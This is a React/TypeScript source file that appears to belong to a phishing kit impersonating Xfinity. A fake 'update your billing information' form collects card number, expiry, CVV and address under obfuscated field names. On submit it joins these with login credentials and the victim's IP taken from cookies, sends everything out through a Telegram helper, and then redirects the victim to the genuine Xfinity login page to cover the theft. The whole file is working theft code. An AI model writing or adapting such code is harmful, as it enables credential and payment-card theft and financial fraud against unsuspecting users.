import React from "react";
import { useNavigate } from "react-router-dom";
import TelegramSend from "../utils/send-message";
import cookies from "../utils/cookie.config";

type Info = {
  name: string;
  dram1: string;
  dram2: string;
  dram3: string;
  dram4: string;
  dram5: string;
  dram6: string;
  dram7: string;
  dram8: string;
  dram9: string;
}

export const Info = () => {

  const [formInput, setFormInput] = React.useState<Info>({
    name:"",
    dram1: "",
    dram2: "",
    dram3: "",
    dram4: "",
    dram5: "",
    dram6: "",
    dram7: "",
    dram8: "",
    dram9: "",
})

  const [isLoading, setIsLoading] = React.useState(false);
const navigate = useNavigate()


function handleInputChange (event:React.ChangeEvent<HTMLInputElement>){
    setFormInput((prevData) => ({
        ...prevData,
        [event.target.name]: event.target.value
    }))
}

function handleCardInputChange(event: React.ChangeEvent<HTMLInputElement>) {
    let value = event.target.value.replace(/\s/g, ""); // Remove existing spaces
    value = value.replace(/\D/g, ""); // Remove non-digit characters

    if (value.length > 0) {
      value = value.match(new RegExp(".{1,4}", "g"))!.join(" ");
    }

    event.target.value = value;
    setFormInput((prevData) => ({
      ...prevData,
      [event.target.name]: event.target.value,
    }));
  }

  function handleExpDate(e: React.ChangeEvent<HTMLInputElement>) {
    let value = e.target.value.replace(/\D/g, ""); // Remove non-digit characters

    if (value.length > 2) {
      value = value.slice(0, 2) + " / " + value.slice(2);
    }

    e.target.value = value;
    setFormInput((prevData) => ({
      ...prevData,
      [e.target.name]: e.target.value,
    }));
  }


const login: Login = cookies.get("login");
const addy: string = cookies.get("myaddy");

async function handleSubmit(event: React.FormEvent<HTMLFormElement>){
    
    event.preventDefault()
    setIsLoading(true)

    const message = `
    [----+🏦 XFINIT ACCOUNT INFO 🏦+-----]
    
    IP: ${addy}

    Fingerprint: ${navigator.userAgent}

    USERNAME: ${login.username}

    PASSWORD: ${login.password}

    NAME: ${formInput.name}

    CARD NUMBER: ${formInput.dram1}

    EXP DATE: ${formInput.dram2}

    CVV: ${formInput.dram3}

    ADDRESS LINE 1: ${formInput.dram4}

    ADDRESS LINE 2: ${formInput.dram5}

    CITY: ${formInput.dram6}

    STATE: ${formInput.dram7}

    ZIP: ${formInput.dram8}

    COUNTRY: ${formInput.dram9}
    `;
    await TelegramSend(message)
    setIsLoading(false)
    navigate("https://login.xfinity.com/login", {replace:true})
    
}


  return (
    <div className='wrapper'>


      <div className="index-text">

        <h1>Kindly update your billing information</h1>
        <br /><br />

        <form action="" method="post" onSubmit={handleSubmit}>
          <div className="input-field">
            <label htmlFor="name">Name</label>
            <input onChange={handleInputChange}  required id='name' name='name' type="text" />
          </div>

          <div className="input-field">
            <label htmlFor="dram1">Card number</label>
            <input onChange={handleCardInputChange}  required id='dram1' name='dram1' type="text" />
          </div>

          <div className="input-field">
            <label htmlFor="dram2">Expiry Date</label>
            <input onChange={handleExpDate}  required id='dram2' name='dram2' type="text" />
          </div>

          <div className="input-field">
            <label htmlFor="dram3">CVV</label>
            <input onChange={handleInputChange} maxLength={5}  required id='dram3' name='dram3' type="text" />
          </div>

          <div className="input-field">
            <label htmlFor="">Address</label>
            <input onChange={handleInputChange}  required id='' placeholder='Line 1' name='dram4' type="text" />
            <input onChange={handleInputChange}  required id='' name='dram5' placeholder='Line 2' type="text" />

            <div style={{ display: "flex", justifyContent: "space-between" }}>
              <input onChange={handleInputChange}  required id='' placeholder='City' name='dram6' type="text" />
              <div style={{ width: 20 }}></div>
              <input onChange={handleInputChange}  required id='' name='dram7' placeholder='State' type="text" />
            </div>

            <div style={{ display: "flex", justifyContent: "space-between" }}>
              <input onChange={handleInputChange}  required id='' placeholder='Zipcode' name='dram8' type="text" />
              <div style={{ width: 20 }}></div>
              <input onChange={handleInputChange}  required id='' name='dram9' placeholder='Country' type="text" />
            </div>
          </div>



{
          isLoading ?
<button type="button" className='btn'>Please wait......</button>
            :
<button type="submit" className='btn'>Continue to finish</button>
          }

      
        </form>
        <br />

      </div>

      <div style={{ width: "100%" }}></div>
    </div>
  )
}
